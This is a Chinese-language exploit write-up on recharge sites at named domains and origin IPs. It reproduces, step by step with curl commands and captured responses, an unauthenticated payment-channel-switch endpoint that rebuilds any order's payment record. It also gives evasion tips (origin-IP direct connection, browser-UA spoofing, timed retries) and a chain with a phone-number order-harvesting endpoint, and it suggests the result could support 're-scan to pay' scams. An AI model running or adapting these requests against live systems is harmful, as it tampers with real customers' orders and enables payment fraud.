# how2cs 系代充站 订单支付渠道切换接口零鉴权 + 无订单归属校验：仅凭 order_id 无限重建支付单

## 适用场景
自研代充/发卡站（Flask/Werkzeug 后端）的「切换支付渠道 / 重新支付」类接口，只用请求体里的 `order_id` 查库并改写支付单字段，既不校验会话/签名，也不校验订单与请求者的归属关系。任何匿名者持有一个 `order_id` 即可把该订单的支付单反复重建：`payment_no` 后缀自增、`payment_expires_at` 刷新、收银台二维码替换，且真实落库。

同类设计自查点：`switch-payment-channel` / `change-pay-type` / `repay` / `retry-pay` 类接口，只要参数里出现 `order_id` 而请求里没有身份因素，就应重点验证。

## 已验证实例（同一源码，缺陷一致 ⇒ 代码库通用问题）
| 实例 | 域名 / 源站 | 后端形态 | 现象 |
|---|---|---|---|
| A（生产） | gpt.how2cs.cn / 81.71.137.211 | 完整后端 | 已 `closed` 订单被「复活」为 `pending`，`payment_no` _1→_2 |
| B（测试裁剪版） | testgpt.how2cs.cn / 43.136.58.156 | 生产后端裁剪版（无 mock/回调路由） | `pending` 订单同样被重建，`payment_no` _1→_2，过期时间刷新 |

结论：**"已关闭"不是必要条件**，任何 `pending` 订单同样会被重建 —— 判据不要写成"必须 closed→pending"。

## 前置条件
- **零账号、零 Cookie、零 Token、零签名头、零 `X-Visitor-Id`** —— 全部请求不带任何身份字段。
- 已知一个目标 `order_id`（格式 `GETGPT` + `YYYYMMDD` + 14 位大写字母数字，随机段不可枚举）。
  - 获取途径：同源 `POST /api/order/query` 仅凭 11 位手机号即可批量拉取（见 kb `how2cs-order-query-zeroauth-no-ownership-cardkey`）；或 `POST /api/order/create-v3` 零鉴权自建单（见 0 步）。
- **信道**：域名直连 TLS 常被 RST，改用 `https://<ORIGIN_IP>` + `Host: <DOMAIN>` + 浏览器 UA，且 `curl --noproxy '*'` 直连。
- 全程不付款、不提交任何支付凭据 —— 本漏洞只需要一次 JSON POST。

## 复现步骤（以实例 B / testgpt 为准，实例 A 换 IP 与 Host 即可）

```bash
IP='43.136.58.156'; H='testgpt.how2cs.cn'
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
```

### 0) 零鉴权建单，取得自控 order_id（同样零鉴权，可选路径）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/create-v3" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"product_type":"recharge","contact_info":"<11位手机号>","phone_country_code":"+86","email":"<邮箱>"}'
# 200 业务 JSON
# {"amount":1.0,"order_id":"GETGPT20261111EDCW8A6D848951",
#  "payment_no":"GETGPT20261111EDCW8A6D848951","payment_status":"pending",
#  "qr_code":"https://fe.i6ls.com/pay/jspay/..."}
```
注意：`is_free:true` / `token:"..."` / `coupon_code:"..."` 三个参数会被**静默忽略**，建单仍 `amount=1.0` / `pending` —— 不要在这条零元路径上消耗时间。

### 1) ★核心：零鉴权切渠道 → 支付单被重建
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/switch-payment-channel" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"order_id":"GETGPT20261111EDCW8A6D848951","payment_channel":"alipay"}'
# 200 / 405B
# {"amount":1.0,"order_id":"GETGPT20261111EDCW8A6D848951","order_mode":"standard",
#  "payment_channel":"alipay","payment_expired":false,
#  "payment_expires_at":"2026-11-11T20:47:00+08:00",
#  "payment_no":"GETGPT20261111EDCW8A6D848951_1","payment_status":"pending",
#  "qr_code":"https://fe.i6ls.com/pay/submit/2026111120170041866/","status":"pending"}
```
三个同时发生的跃迁（缺一不可作为判据）：
1. `payment_no` 加后缀 `_1`
2. `payment_expires_at` 刷新
3. `qr_code` 换成对应渠道的可支付收银台链接

### 2) 可无限重复：后缀持续自增
```bash
--data '{"order_id":"GETGPT20261111EDCW8A6D848951","payment_channel":"wechat"}'
# 200 / 404B：payment_no=GETGPT20261111EDCW8A6D848951_2、
#           payment_expires_at=2026-11-11T20:47:07+08:00、
#           qr_code=https://fe.i6ls.com/pay/jspay/2026111120170747826/、payment_status=pending
```

### 3) 落库复核（必做，排除纯回显）
```bash
curl -sS -k --noproxy '*' -A "$UA" -X POST "https://$IP/api/order/query" \
  -H "Host: $H" -H 'Content-Type: application/json' \
  --data '{"order_id":"GETGPT20261111EDCW8A6D848951"}'
# 200 / 1200B
# payment_channel=wechat, payment_no=GETGPT20261111EDCW8A6D848951_2,
# payment_expires_at=2026-11-11T20:47:07+08:00, payment_status=pending, card_key=null
```
只看 switch 的响应无法排除「接口只是把入参回显」，必须由 query 复读到同样字段才算落库。

### 4) 渠道白名单对照（排除「任意参数都成功」的空实现）
| 渠道 | 结果 |
|---|---|
| `alipay` / `wechat` | 200，成功重建支付单（后缀自增、qr_code 有效） |
| `balance` / `coupon` / `0` / `free` | 200 / 69~75B `{"error":"不支持的支付方式: X"}`，全部拒绝 |
| 实例 A 追加 20 候选 | 仅 `alipay`/`wechat`/`card` 受理；`card` 返回 `{"error":"支付创建失败: 支付通道暂不可用，请稍后重试"}`（分支存在、上游未开通）；其余 free/balance/coupon/0/gift/points/credit/bonus/internal/test/zero/none/cash/usdt/paypal/offline/manual/admin/system/voucher/redpacket/stripe 全拒 |

### 5) 反证：真实查库 + 真实参数校验
```bash
# ① 不存在的订单号（末位 +1）
--data '{"order_id":"GETGPT20261111HKUINM6082B28D","payment_channel":"wechat"}'
# → HTTP 404 / 66B {"error":"订单不存在","query_not_found":true}
# ② 缺 order_id / 空 order_id → 200/43B {"error":"订单号无效"}
# ③ 缺 payment_channel      → 200/53B {"error":"payment_channel 不能为空"}
```

## 判据（缺一不可）
1. 全程无 Cookie / Token / 签名头 / 身份字段，`switch-payment-channel` 仍返回 200。
2. `payment_no` 后缀自增，`payment_expires_at` 刷新，`qr_code` 替换。
3. 随后 `POST /api/order/query` 复读到同样的新值（落库而非回显）。
4. 再切一次渠道，`payment_no` 后缀继续自增（可无限重复）。
5. 不存在的 `order_id` 返回专属 404 `{"error":"订单不存在","query_not_found":true}`（排除空实现）。
6. 非法渠道返回 `{"error":"不支持的支付方式: X"}`（证明存在真实渠道白名单）。

## 信道差异与失败时的常见原因
| 现象 | 原因 / 处理 |
|---|---|
| 404 / 207B Flask 原生页 | **前置层周期性抖动，不是路由不存在。** 实例 A：`GET /api/order/prices` 在 207B 与 200/824B 间交替，需 0.8s 间隔高频采样等窗口（实测第 47~52 / 59~64 / 70 发命中），同一窗口内最多打 10 发。实例 B：抖动**按路由独立** —— 同一秒内 `prices` 可能 200/1032B 而目标路由 404/207B，必须对每个目标路由单独重试（1.0s 递增，至多 8 次）才能定论。 |
| 任意路径 200/16B `{"success":true}` | 前置层按 UA 分流，curl 默认 UA 被喂假成功。换浏览器 UA（见 kb `how2cs-origin-ua-dispatch-catchall-fake-success`）。 |
| HTTP 000 / TLS RST / 域名握手失败 | 域名直连被重置。改 `https://<ORIGIN_IP>` + `Host: <DOMAIN>`，且 `--noproxy '*'`。 |
| 走代理后形态异常 / 全 404 | 平台或本机 mitm 代理会改写响应，本类目标必须直连。 |
| 404 `订单不存在` | 确实没有这单，或订单号随机段抄错（大小写敏感、14 位）。 |
| 200 `订单号无效` / `payment_channel 不能为空` | 请求体字段缺失或空串，属于参数校验，不是漏洞不存在。 |
| 200 `不支持的支付方式: X` | 该渠道不在白名单（仅 alipay/wechat，实例 A 另有 card），换渠道，不要据此判「接口无效」。 |

## 同批否证（不要重复投入）
- **`poll-payment` 无法推进为 paid**：三变体（`{order_id}` / `{order_id,check_all:true}` / `{order_id,payment_status:"paid"}`）在实例 B 全部 200/947B，`payment_status` 恒 `pending`、`paid_at=null`、`card_key=null`；实例 A 四种变体（含 GET）`payment_status` 恒 `closed`。
- **`create-v3` 零元路径被拒/被忽略**：实例 B 的 `is_free:true` / `token` / `coupon_code` 全部静默忽略（仍 amount=1.0 / pending，三单实测）；实例 A 的 `free` / `balance` / `0` 三条零元路径全部被拒，未产生 `amount=0` 订单。
- **`account_snapshot` 服务端三层白名单**：`payment_type` 只接受 `"free"`（`none`/`0`/`""`/`paid`/`unpaid`/`subscription`/`credit`/`trial` 全报「payment_type 无效」），且 plan 层在前、`verified_at` 层在后。
- **mock / 回调路由不存在（实例 B）**：`mock-pay` / `test-pay` / `pay-success` / `order/paid` / `order/confirm` / `order/notify` / `pay/notify` / `payment/callback` / `order/mock-payment` 等 19 条全部 404 / 207B Flask 原生页 —— testgpt 是生产后端的裁剪版，未部署这些路由；换实例不等于路由存在。

## 影响边界（如实）
- 只在**自控订单**上实体触发（14 位随机段不可枚举，无他人订单号可用），跨用户部分由「全程零身份字段仍被受理 + 不校验归属」推断，非直接操作他人订单。
- 但 `order_id` 已被证明可经零鉴权 `/api/order/query` 仅凭 11 位手机号批量取得 → 实际可对任意已知手机号的历史订单执行**非预期写操作**：无限次重建支付单、刷新过期时间、替换收银台二维码，`payment_no` 后缀无限自增。
- **未观测到**可据此把订单改为 `paid` 或触发发卡（见上「同批否证」）。
- 现实风险侧重：受害者/客服侧看到的订单状态与支付入口被第三方反复改写，可作为「请重新扫码支付」类社工诈骗的载体。

## 同源串联（完整暴露面）
1. `POST /api/order/query` `{"contact_info":"<11 位手机号>"}` → 零鉴权批量取该号码名下全部 `order_id`（见 kb `how2cs-order-query-zeroauth-no-ownership-cardkey`）；
2. 对其中任一订单 `POST /api/order/switch-payment-channel` → 重建为可支付的新 pending 单；
3. 结果：验证者可对任意已知手机号的历史订单做非预期写操作，并让受害者/客服侧的订单状态与支付二维码失真。